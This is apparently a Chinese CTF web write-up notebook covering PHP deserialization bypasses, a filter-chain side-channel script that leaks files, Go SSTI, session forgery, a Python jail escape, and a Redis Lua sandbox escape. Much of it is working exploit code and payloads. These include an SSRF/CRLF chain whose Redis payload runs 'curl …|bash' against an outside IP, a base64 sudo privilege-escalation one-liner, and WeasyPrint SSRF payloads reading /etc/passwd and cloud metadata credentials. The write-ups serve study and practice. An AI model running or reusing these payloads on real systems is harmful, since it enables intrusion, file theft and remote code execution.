##### 类属性的数量不一致

这个描述近乎于cve-2016-7124

O:1:"A":3:{s:4:"info";O:1:"B":1:{s:3:"end";N;}s:3:"end";s:1:"1";}
效果也是

这个的确是GC回收的衍生，就是数据结果指针发生了异常

##### 深入思考

fast-destruct的本质是序列化的字符串格式不对导致反序列失败反而成为垃圾数据然后触发强行GC

本质都是GC回收机制在存在destruct的前提下绕过wakeup衍生

但是如果想要不执行wakup，就必须在有wakup魔术方法的那个类的结构进行破坏，可以采用删除分号或者属性数量不一致的方法

#### 4.php引用赋值&

在php里，我们可使用引用的方式让两个变量同时指向同一个内存地址，这样对其中一个变量操作时，另一个变量的值也会随之改变。

#### 5.使用C绕过

在这里，当开头添加为c的时候

只能执行destruct函数，无法添加任何方法

```php
<?php
error_reporting(0);
highlight_file(__FILE__);

class ctfshow{

    public function __wakeup(){
        die("not allowed!");
    }

    public function __destruct(){
        system($this->ctfshow);
    }

}

$data = $_GET['1+1>2'];

if(!preg_match("/^[Oa]:[\d]+/i", $data)){
    unserialize($data);
}
?>

<?php
class ctfshow{

    public function __wakeup(){
        die("not allowed!");
    }

    public function __destruct(){
        system($this->ctfshow);
    }

}
$a=new ctfshow();
echo serialize($a);
#O:7:"ctfshow":0:{}
````

这里也是这样的，直接传入

```
C:8:"Saferman":0:{}
```

### 无回显file函数的新思路

最后这个file函数是真的很难，file将一个文件读取到数组内，但是这里没有回显，该怎么处理呢

#### 1.filter-chain造成rce

这是一种新的思路，先从这里说起

![image-20230826221100047](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230826221100047.png)

这里是通过利用filter的特性

[GitHub - synacktiv/php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator)

filter可以通过各种的编码和字符集转换，构造出不同的字符，然后包含到文件内部中

如果是使用了include函数，file_get_content函数等，会直接包含到页面里面，可以直接rce，但是这里是file函数，不能执行

#### 2.侧信道攻击

> 真的难找，找了6个小时才找出来的

什么是侧信道。侧信道其实就是根据一个二元或者多元条件关系差，可以让我们以”盲注”的形式，去获取某些信息的一种方法，测信道广义上是非常广泛的。在web题目中他们通常以盲注的形式出现

通过构造fliter链子，不断的请求内存区域的同一块资源区

通过判断彼此之间服务器响应的时间差值，来得到最终的flag

```python
import requests
import sys
from base64 import b64decode

def join(*x):
	return '|'.join(x)

def err(s):
	print(s)
	raise ValueError

def req(s):
	data =f'php://filter/{s}/resource=/flag'

	url="http://39.105.5.7:43213/?my[secret.flag=C:8:%22Saferman%22:0:{}&secret="+data
	return requests.get(url).status_code == 500

blow_up_enc = join(*['convert.quoted-printable-encode']*1000)
blow_up_utf32 = 'convert.iconv.L1.UCS-4LE'
blow_up_inf = join(*[blow_up_utf32]*50)

header = 'convert.base64-encode|convert.base64-encode'

# Start get baseline blowup
print('Calculating blowup')
baseline_blowup = 0
for n in range(100):
	payload = join(*[blow_up_utf32]*n)
	if req(f'{header}|{payload}'):
		baseline_blowup = n
		break
else:
	err('something wrong')

print(f'baseline blowup is {baseline_blowup}')

trailer = join(*[blow_up_utf32]*(baseline_blowup-1))

assert req(f'{header}|{trailer}') == False

print('detecting equals')
j = [
	req(f'convert.base64-encode|convert.base64-encode|{blow_up_enc}|{trailer}'),
	req(f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.base64-encode{blow_up_enc}|{trailer}'),
	req(f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.iconv..CSISO2022KR|convert.base64-encode|{blow_up_enc}|{trailer}')
]
print(j)
if sum(j) != 2:
	err('something wrong')
if j[0] == False:
	header = f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.base64-encode'
elif j[1] == False:
	header = f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.iconv..CSISO2022KRconvert.base64-encode'
elif j[2] == False:
	header = f'convert.base64-encode|convert.base64-encode'
else:
	err('something wrong')
print(f'j: {j}')
print(f'header: {header}')

flip = "convert.quoted-printable-encode|convert.quoted-printable-encode|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.10646-1:1993|convert.base64-decode|convert.base64-encode"
r2 = "convert.iconv.CSUNICODE.UCS-2BE"
r4 = "convert.iconv.UCS-4LE.10646-1:1993"

def get_nth(n):
	global flip, r2, r4
	o = []
	chunk = n // 2
	if chunk % 2 == 1: o.append(r4)
	o.extend([flip, r4] * (chunk // 2))
	if (n % 2 == 1) ^ (chunk % 2 == 1): o.append(r2)
	return join(*o)

rot1 = 'convert.iconv.437.CP930'
be = 'convert.quoted-printable-encode|convert.iconv..UTF7|convert.base64-decode|convert.base64-encode'
o = ''

def find_letter(prefix):
	if not req(f'{prefix}|dechunk|{blow_up_inf}'):
		# a-f A-F 0-9
		if not req(f'{prefix}|{rot1}|dechunk|{blow_up_inf}'):
			# a-e
			for n in range(5):
				if req(f'{prefix}|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
					return 'edcba'[n]
					break
			else:
				err('something wrong')
		elif not req(f'{prefix}|string.tolower|{rot1}|dechunk|{blow_up_inf}'):
			# A-E
			for n in range(5):
				if req(f'{prefix}|string.tolower|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
					return 'EDCBA'[n]
					break
			else:
				err('something wrong')
		elif not req(f'{prefix}|convert.iconv.CSISO5427CYRILLIC.855|dechunk|{blow_up_inf}'):
			return '*'
		elif not req(f'{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
			# f
			return 'f'
		elif not req(f'{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
			# F
			return 'F'
		else:
			err('something wrong')
	elif not req(f'{prefix}|string.rot13|dechunk|{blow_up_inf}'):
		# n-s N-S
		if not req(f'{prefix}|string.rot13|{rot1}|dechunk|{blow_up_inf}'):
			# n-r
			for n in range(5):
				if req(f'{prefix}|string.rot13|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
					return 'rqpon'[n]
					break
			else:
				err('something wrong')
		elif not req(f'{prefix}|string.rot13|string.tolower|{rot1}|dechunk|{blow_up_inf}'):
			# N-R
			for n in range(5):
				if req(f'{prefix}|string.rot13|string.tolower|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
					return 'RQPON'[n]
					break
			else:
				err('something wrong')
		elif not req(f'{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
			# s
			return 's'
		elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
			# S
			return 'S'
		else:
			err('something wrong')
	elif not req(f'{prefix}|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
		# i j k
		if req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'k'
		elif req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'j'
		elif req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'i'
		else:
			err('something wrong')
	elif not req(f'{prefix}|string.tolower|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
		# I J K
		if req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'K'
		elif req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'J'
		elif req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'I'
		else:
			err('something wrong')
	elif not req(f'{prefix}|string.rot13|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
		# v w x
		if req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'x'
		elif req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'w'
		elif req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'v'
		else:
			err('something wrong')
	elif not req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
		# V W X
		if req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'X'
		elif req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'W'
		elif req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
			return 'V'
		else:
			err('something wrong')
	elif not req(f'{prefix}|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
		# Z
		return 'Z'
	elif not req(f'{prefix}|string.toupper|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
		# z
		return 'z'
	elif not req(f'{prefix}|string.rot13|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
		# M
		return 'M'
	elif not req(f'{prefix}|string.rot13|string.toupper|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
		# m
		return 'm'
	elif not req(f'{prefix}|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
		# y
		return 'y'
	elif not req(f'{prefix}|string.tolower|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
		# Y
		return 'Y'
	elif not req(f'{prefix}|string.rot13|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
		# l
		return 'l'
	elif not req(f'{prefix}|string.tolower|string.rot13|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
		# L
		return 'L'
	elif not req(f'{prefix}|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
		# h
		return 'h'
	elif not req(f'{prefix}|string.tolower|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
		# H
		return 'H'
	elif not req(f'{prefix}|string.rot13|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
		# u
		return 'u'
	elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
		# U
		return 'U'
	elif not req(f'{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
		# g
		return 'g'
	elif not req(f'{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
		# G
		return 'G'
	elif not req(f'{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
		# t
		return 't'
	elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
		# T
		return 'T'
	else:
		err('something wrong')

print()
for i in range(100):
	prefix = f'{header}|{get_nth(i)}'
	letter = find_letter(prefix)
	# it's a number! check base64
	if letter == '*':
		prefix = f'{header}|{get_nth(i)}|convert.base64-encode'
		s = find_letter(prefix)
		if s == 'M':
			# 0 - 3
			prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
			ss = find_letter(prefix)
			if ss in 'CDEFGH':
				letter = '0'
			elif ss in 'STUVWX':
				letter = '1'
			elif ss in 'ijklmn':
				letter = '2'
			elif ss in 'yz*':
				letter = '3'
			else:
				err(f'bad num ({ss})')
		elif s == 'N':
			# 4 - 7
			prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
			ss = find_letter(prefix)
			if ss in 'CDEFGH':
				letter = '4'
			elif ss in 'STUVWX':
				letter = '5'
			elif ss in 'ijklmn':
				letter = '6'
			elif ss in 'yz*':
				letter = '7'
			else:
				err(f'bad num ({ss})')
		elif s == 'O':
			# 8 - 9
			prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
			ss = find_letter(prefix)
			if ss in 'CDEFGH':
				letter = '8'
			elif ss in 'STUVWX':
				letter = '9'
			else:
				err(f'bad num ({ss})')
		else:
			err('wtf')

	print(end=letter)
	o += letter
	sys.stdout.flush()

"""
We are done!! :)
"""

print()
d = b64decode(o.encode() + b'=' * 4)
# remove KR padding
d = d.replace(b'$)C',b'')
print(b64decode(d))
```

思路来源

> [Webの侧信道初步认识 | Boogiepop Doesn’t Laugh (boogipop.com)](https://boogipop.com/2023/05/08/Web%E4%BE%A7%E4%BF%A1%E9%81%93%E5%88%9D%E6%AD%A5%E8%AE%A4%E8%AF%86/)

## 22.[CISCN 2023 初赛]go_session(复现)

给了我们源码

```go
package route

import (
	"github.com/flosch/pongo2/v6"
	"github.com/gin-gonic/gin"
	"github.com/gorilla/sessions"
	"html"
	"io"
	"net/http"
	"os"
)

var store = sessions.NewCookieStore([]byte(os.Getenv("SESSION_KEY")))

func Index(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] == nil {
		session.Values["name"] = "guest"
		err = session.Save(c.Request, c.Writer)
		if err != nil {
			http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
			return
		}
	}

	c.String(200, "Hello, guest")
}

func Admin(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] != "admin" {
		http.Error(c.Writer, "N0", http.StatusInternalServerError)
		return
	}
	name := c.DefaultQuery("name", "ssti")
	xssWaf := html.EscapeString(name)
	tpl, err := pongo2.FromString("Hello " + xssWaf + "!")
	if err != nil {
		panic(err)
	}
	out, err := tpl.Execute(pongo2.Context{"c": c})
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	c.String(200, out)
}

func Flask(c *gin.Context) {
	session, err := store.Get(c.Request, "session-name")
	if err != nil {
		http.Error(c.Writer, err.Error(), http.StatusInternalServerError)
		return
	}
	if session.Values["name"] == nil {
		if err != nil {
			http.Error(c.Writer, "N0", http.StatusInternalServerError)
			return
		}
	}
	resp, err := http.Get("http://127.0.0.1:5000/" + c.DefaultQuery("name", "guest"))
	if err != nil {
		return
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	c.String(200, string(body))
}
```

源码信息如下：

1.访问tndex的路由，如果没有session值的携带，会自动给我们赋值成guest

2.admin路由，对我们的session进行一次检测，然后如果为guset就返回no，如果是admin的值就将我们输入的name参数作为输出。

这里使用的html.EscapeString(）将输入的name值的进行html转义，这里可能存在ssti的问题

flask路由上跑了一个flask的服务

resp, err := http.Get(“<http://127.0.0.1:5000/>“ + c.DefaultQuery(“name”, “guest”))

传值的时候需要使用

?name=%3fname=123

### 伪造session提权为admin

题目中没有给我session的key值

直接猜测服务器的key值是空

在本地搭建go网页，获取session-name

### ssti注入

这里是go的后端，存在pongo的注入

在django的注入中

Admin(c *gin.Context)，将输入的值传递给pongo2.Context{“c”: c}

这里存在可能的ssti，

在tags的文档里面看到可以使用{ % % }包裹目标的play去注入

gin框架呢存在一个referce的参数可控，request的host属性可以控制，这里可以使用referce去获取host报头里面的refer属性

然后转入到Admin（）内存在模板注入

### flask热调试

在提权为admin之后，访问flask路由，随便传参让他报错

发现app.py 的路由，然后开启的debug

可以通过上传文件的方式覆盖app.py进行命令执行

```python
Content-Disposition: form-data; name="n"; filename="1.py"
Content-Type: text/plain

from flask import *
import os
app = Flask(__name__)

@app.route('/')
def index():
    name = request.args['name']
    file=os.popen(name).read()
    return file

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)
```

使用go 的saveuploadfile方法去储存上传文件

{ {c.SaveUploadedFile(c.FormFile(“file”),”/app/server.py”) } }

但是这里的“”被过滤了

使用Context.HandlerName()函数去截取

此函数可以返还主处理函数的名称

使用c.HandlerName()|last),去获取“file”字符串

然后覆盖app.py去执行

## 23.羊城杯决赛web3

phpsession伪造

这里是另外一种形式的伪造

上问题代码

```php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['username']) && !empty($_POST['username'])) {
        $_SESSION['username'] = $_POST['username'];

        if (!isset($_SESSION['memos'])) {
            $_SESSION['memos'] = [];
        }
```

可以看到这里接受了一个username参数作为session的值

momo.php这里

```php
if (isset($_POST['memo']) && !empty($_POST['memo'])) {
    $_SESSION['memos'][] = $_POST['memo'];
}

if (isset($_POST['backup'])) {
    $backupMemos = implode(PHP_EOL, $_SESSION['memos']);

    $random = bin2hex(random_bytes(8));
    $filename = '/tmp/' . $_SESSION['username'] . '_' . $random;
```

可以看到我们写入的内容会被储存tmp下的临时目录，名字是usernam和随机数

服务提供了下载的方法 ，包括也可以自定义下载后缀

```php
$compressedData = str_rot13($backupMemos);
       $filename .= '.' . $compressionMethod;
       $mimeType = 'text/plain';
       while (strpos($filename, '../') !== false) {
           $filename = str_replace('../', '', $filename);
       }
       break;
```

如果自定义下载后缀，可以看到这里会将可能路劲穿越全部去掉

最后看到这里

```php
<?php if (isset($_SESSION['admin']) && $_SESSION['admin'] === true) : ?>
         <li><?php system("cat /flag"); ?></li> <!-- Only admin can get flag -->
```

如果session的admin值是true，我们就可以得到flag

这里显然是要伪造session为admin，然后得到flag

但是admin的值我们没法直接控制

#### php的session储存机制

session会被储存在/tmp目录下面

php的session是存放在文件中的 默认位置是`/tmp/sess_PHPSESSID`。如果用户名是sess，PHPSESSID设置成随机数

这里可以看到，储存的文件名字是session里面的username加下划线加phpsessid的随机数

如果把名字设置为sess，在里面写入我们想要的session，就可以做到伪造身份

```php
<?php
session_start();
ini_set('session.serialize_handler','php');
  $_SESSION['username'] = 'AsaL1n' ;
  $_SESSION['admin'] = true;
  //$fileContents = $_SESSION['file_contents'];
  echo $fileContents;
 // var_dump($_SESSION);
  $session_id = session_id();
  echo $session_id;
?>
```

然后找我们生成的session内容，然后输出

```
username|s:6:"AsaL1n";admin|b:1;
```

这里ro13转码下，就可以

只要我们注册一个sess的用户，然后写入自己转码之后的内容

然后下载的时候使用空后缀

这样会被写入tmp下面，然后获得那串随机数，伪造phpsessid就可以伪造admin

## 24.对内赛 escape plan

越做越喜欢

给了源码

```
# Docker images --> python:3.8-alpine
# No permission to cat /flag
# Please run /readflag
import base64
from flask import Flask, request

cmd = request.form.get("cmd", "")
cmd = base64.b64decode(cmd).decode()
black_char = [
    "'", '"', '.', ',', ' ', '+', '*', '/',
    'os', 'sys', 'io', 'subprocess', 'system', 'popen',
    '__', 'exec', 'eval', 'str', 'import', 'bytes',
    'except', 'if', 'for', 'while', 'pass',
    'with', 'assert', 'break', 'class', 'raise',
    '0', '1', '2', '3', '4', '5', '6', '7', '8', '9',
]
try:
    eval(cmd)
except Exception as e:
    msg = "error, " + str(e)
```

被ban了很多字符，简单的用unicode绕过就可以了

```python
import requests
import base64

u = '𝟢𝟣𝟤𝟥𝟦𝟧𝟨𝟩𝟪𝟫'

payload = "X19pbXBvcnRfXygnb3MnKS5wb3BlbigncGluZyA3MDZoZHQuZG5zbG9nLmNuJykucmVhZCgp"

CMD = f"𝐞val(vars(𝐞val(ⅼist(dict(_a_aiamapaoarata_a_=()))[len([])][::len(ⅼist(dict(aa=()))[len([])])])(ⅼist(dict(b_i_n_a_s_c_i_i_=()))[len([])][::len(ⅼist(dict(aa=()))[len([])])]))[ⅼist(dict(a_2_b1_1b_a_s_e_6_4=()))[len([])][::len(ⅼist(dict(aa=()))[len([])])]](ⅼist(dict({payload}=()))[len([])]))"

CMD = CMD.translate({ord(str(i)): u[i] for i in range(10)})
url="http://150.158.160.64:30281/?cmd="
print(CMD)
cmd = base64.b64encode(CMD.encode()).decode()
print(cmd)
url=url+cmd
requ=requests.get(url=url)
```

## 25.对内赛 ezcms

说是sms，实际上是自己写的漏洞

漏洞点出在如下代码

![image-20230926194117399](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230926194117399.png)

在这里

end函数存在问题

```
end 函数原本的作用就是返回数组的最后一个元素，在上面看的是正常的。但是如果我们这里把对数组赋值的顺序换一下(先给 arr[2] 赋值)，可以看到结果就变了。
继续尝试会发现 reset 函数也是一样，第一个给数组赋值的值就是 reset 函数返回的值，并不一定是arr[0]。
所以构造playloadfilename[1] = php
filename[0] = png
end取的是png能通过校验
在后面拼接 $filename 时候，再一次拼接到后缀名
```

这里上传木马

然后sudio提权

```
echo "c3VkbyBhcHQtZ2V0IHVwZGF0ZSAtbyBBUFQ6OlVwZGF0ZTo6UHJlLUludm9rZTo6PScvYmluL2NhdCAvcm9vdC9mbGFnZ2dfMXNfaGVyZSc="|base64 -d|bash
```

得到flag

## 26.对内赛 easyjs

上来给了源码

![image-20230926195148770](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230926195148770.png)

看到这里，可以知道proxy这个地方接受一个url为参数

在appjs里面，监听3000端口，可以通过上面的ssrf来访问这里

![image-20230926195659477](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230926195659477.png)

看这里的代码，看到给出了redis的密码

```js
const redisClient = redis.createClient("redis://127.0.0.1:6379", {
    auth_pass: "tHis_1s_Red1s_pAssw0rd",
});
```

ok，没有思路了，下面都是学长教的

看到这里

![image-20230926195954156](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230926195954156.png)

这里调用了restrictToLocalhost这个函数，要求访问时候是本地的ip

这里就有思路，通过ssrf来获得本地的ip，然后打redis

现在需要解决如何将自己构造的恶意数据包添加到第二次访问的数据里面

这里需要CRLF漏洞去打redis

## CRLF

CRLF是 “ 回车+换行 ”（\r\n）的简称。在HTTP协议中，HTTP Header与HTTP Body是用两个CRLF分隔的，浏览器根据这两个CRLF来取出HTTP内容并显示出来。所以，一旦能够控制HTTP消息头中的字符，注入一些恶意的换行，这样我们就能注入一些会话Cookie或者HTML代码。

CRLF漏洞可以造成Cookie会话固定漏洞和反射型XSS（可过waf）的危害

假设注入是这样的

```
http://baidu.com/xxx%0a%0dSet-Cookie:test=123
```

url参数值拼接到Location字符串中，设置成响应头

就会多一个注入头，如果是302的话，相当与我们控制了一个头

测试工具

```
crlffuzz -u "url"
```

还可以配合xxs联合注入

```
添加一个X-XSS-Protection 0 去关
```

这里我们是ssrf，尝试控制，后端接受了我的输入之后

访问url/api/connect?target=

这里拼接进去，就完成看crlf注入

这里是一个cve

## js的组件漏洞自动审计

```
到相关目录下
npm audit
```

![image-20230926201503996](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230926201503996.png)

看到这个地方存在crlf头，这样前面的步骤都已经完成，现在就要看redis如何注入了

## Redis沙盒逃逸漏洞 RCE

Redis一直有一个攻击点,就是在用户连接redis后,可以通过eval命令执行lua脚本，但这个脚本跑在沙箱里,正常情况下无法执行命令,读取文件。Debian以及Ubuntu发行版的源在打包Redis时，在Lua沙箱中遗留了一个对象package，攻击者可以利用这个对象提供的方法加载动态链接库liblua里的函数，进而逃逸沙箱执行任意命令（同时利用该漏洞需要具备可在Redis中执行eval命令的权限）
影响

```
2.2 <= redis < 5.0.13
2.2 <= redis < 6.0.15
2.2 <= redis < 6.2.5
```

payload

```lua
eval 'local io_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_io"); local io = io_l(); local f = io.popen("whoami", "r"); local res = f:read("*a"); f:close(); return res' 0
```

有了上面这些，就可以构造我们的payload 了

```
/api/proxy?url=http://127.0.0.1:3000/api/connect?targetIp=http://127.0.0.1:6379%26headers%5Bhost%5D=%2520%250D%250A%250D%250Aauth%2520tHis_1s_Red1s_pAssw0rd%250D%250Aeval%2520%2527local%2520io_l%2520%253D%2520package.loadlib%2528%2522/usr/lib/x86_64-linux-gnu/liblua5.1.so.0%2522%252C%2520%2522luaopen_io%2522%2529%253B%2520local%2520io%2520%253D%2520io_l%2528%2529%253B%2520local%2520f%2520%253D%2520io.popen%2528%2522curl%252047.120.0.245%257Cbash%2522%252C%2520%2522r%2522%2529%253B%2520local%2520res%2520%253D%2520f%253Aread%2528%2522%252Aa%2522%2529%253B%2520f%253Aclose%2528%2529%253B%2520return%2520res%2527%25200%250D%250Atest%253A%2520
```

url地址来一次解码，然后后端解析接受的再来一次url解码

## 27.羊城杯2023决赛 web4

admin/admin888弱密码登录

然后需要爆破字典

爆破出参数是w1key

使用fuzz字典，发现是无字母rce，直接上payload打就好了

## 28.羊城杯2023决赛 web5

上来先注册，是一个jwt伪造，密钥搞不出来，看来是空的伪造isadmin是true之后，得到pdf界面

可以通过输入网址，得到相关的pdf，看来是将html渲染为pdf

### WeasyPrint导致的ssrf漏洞

WeasyPrint 是一个开源的智能WEB报告生成服务，用它可以方便地在WEB应用中制作生成PDF报告，它能把简单的HTML标记转变成华丽的**、票据、统计报告等，用户在相应的HTML模板或URL链接中填写好要求的字段后就能自动生成PDF报告。

> 允许嵌入短小数字作为HTML标记
>
> 不允许执行Javascript脚本
>
> 不允许执行iframe或类似标记

WeasyPrint对img、embed和object等标签集都进行了重定义但是，存在link属性，允许pdf插入任意形式的网页和本地文件内容

如

```
<link rel=attachment href="file:///root/secret.txt">
或者
<h1>XSS</h1>
```

可能会被解析

存在很多利用方法

```
xss若存在，测试 <h1>XSS</h1>是否解析
若存在XSS，测试是否能使用 <iframe>等标签
若存在XSS，测试用<iframe>,<img>等包含内网或外部js文件

存在ssrf，就尝试 file://,about://,res://
```

payload

```
"><iframe src="http://localhost"></iframe>
<img src=x onerror=document.write('aaaa')>
<img src=x onerror=document.write('aaaa'%2bwindow.location)>
<link rel=attachment href="file:///root/secret.txt">
<iframe src=file:///etc/passwd />
<script>x=new XMLHttpRequest;x.onload=function(){document.write(this.responseText)};x.open("GET","file:///etc/passwd");x.send();</script>
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/>
```

这题限制了必须要包含http之类的内容，我们可以再本地搭建一个1.html的网页

里面的内容是这样的

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
</head>
<body>
<link rel="attachment" href="file:///etc/passwd">
</body>
</html>
```

尝试让网页包含这个页面，输出pdf之后

使用binwalk 去输出

binwalk -e pdf

得到flag

![image-20230927185811169](C:\Users\lenovo\AppData\Roaming\Typora\typora-user-images\image-20230927185811169.png)

## 29 台州市赛初赛 ezphp2

> shi一样，没测好环境就上题，小杯养的

上来看到源码

```php
 <?php
error_reporting(0);
$seed = str_split(uniqid(),10)[1];
extract(getallheaders());
mt_srand($seed);
$flag = str_split(file_get_contents("/flag"));
$result = "";
foreach ($flag as $value){
    $result = $result . chr(ord($value)+mt_rand(1,2));
}
if (isset($answer)){

    if ($answer == substr($result,0,strlen($answer))){
        echo "wow~";
    }else{
        echo "no~";
    }
}else{
    highlight_file(__FILE__);
    echo "no~";
}
```

这里getallheader函数这里存在变量覆盖

传入seed可以覆盖种子

然后使用一个脚本爆破answer的值就可以了

但是传入的所有header会首字母转换大写，所以肯定出不来

这里修一下

```php
 <?php
error_reporting(0);
$Seed = str_split(uniqid(),10)[1];
extract(getallheaders());
mt_srand($Seed);
$flag = str_split(file_get_contents("/flag"));
$result = "";
foreach ($flag as $value){
    $result = $result . chr(ord($value)+mt_rand(1,2));
}
if (isset($Answer)){

    if ($Answer == substr($result,0,strlen($Answer))){
        echo "wow~";
    }else{
        echo "no~";
    }
}else{
    highlight_file(__FILE__);
    echo "no~";
}
```

上脚本

```python
import requests
import time
url ="http://47.120.0.245/fuck.php"
flag=""
for j in range(1,40):
    for i in range(33,127):
        print(i)
        header={
        "seed":"1",
        "answer":flag+"{0}".format(chr(i))
        }
        pro={"http":"127.0.0.1:8080"}
        re=requests.get(url=url, headers=header,proxies=pro)
        if "wow~" in re.text:
            flag+=chr(i)
            print(flag)
            break

```

```php
<?php
$seed="1";
mt_srand($seed);
$flag="hnbh}jgtg`ju`CubM3o~";
$flag = str_split($flag);
foreach ($flag as $value){
    $result = $result . chr(ord($value)-mt_rand(1,2));
    $a=$result;
}
echo $a;
?>
```

## 30[2023]香山杯初赛 meow_blog

> 首先，给了源码

### 1.js身份伪造

> 这里的身份伪造没有任何作用，同时还误导了我去看了一天的style，不过是个知识点，记一下

查看源码身份验证的部分

```js
login: async (req, res, next) => {
      let conn = null;
      try {
          if (req.session.user) {
              return res.redirect('/');
          }
          const username = req.data.username;
          const password = req.data.password;
          if (!username || !password) {
              return res.status(401).render('login', { message: 'Field can\'t be empty.' });
          }
          conn = pool.promise();
          const [formerUserRows] = await conn.query('SELECT * FROM users WHERE username = ? AND password = ?', [username, password])
          if (formerUserRows.length === 0) {
              return res.status(401).render('login', { message: 'Username or password error.' });
          }
          req.session.user = {
              username: username,
              id: formerUserRows[0].id,
              style: formerUserRows[0].style
          }
          return res.redirect('/');
      } catch (err) {
          next(err);
      }
  },
```

由于js是一种弱类型的语言，这里可与直接绕过登录

```js
{"username":"admim","password":{"password":true}}
//这里将传入的值作为对象处理，直接绕过
{“user”:[0],“passwd”:[0]}
username=admin&password[password]=1
```

对于mysql，如果js传入的是一个空数组，会出现这样的报错

> User with login [] was not found

这里将数组直接转换成字符串加入道查询里面了

如果传入一个空对象{}

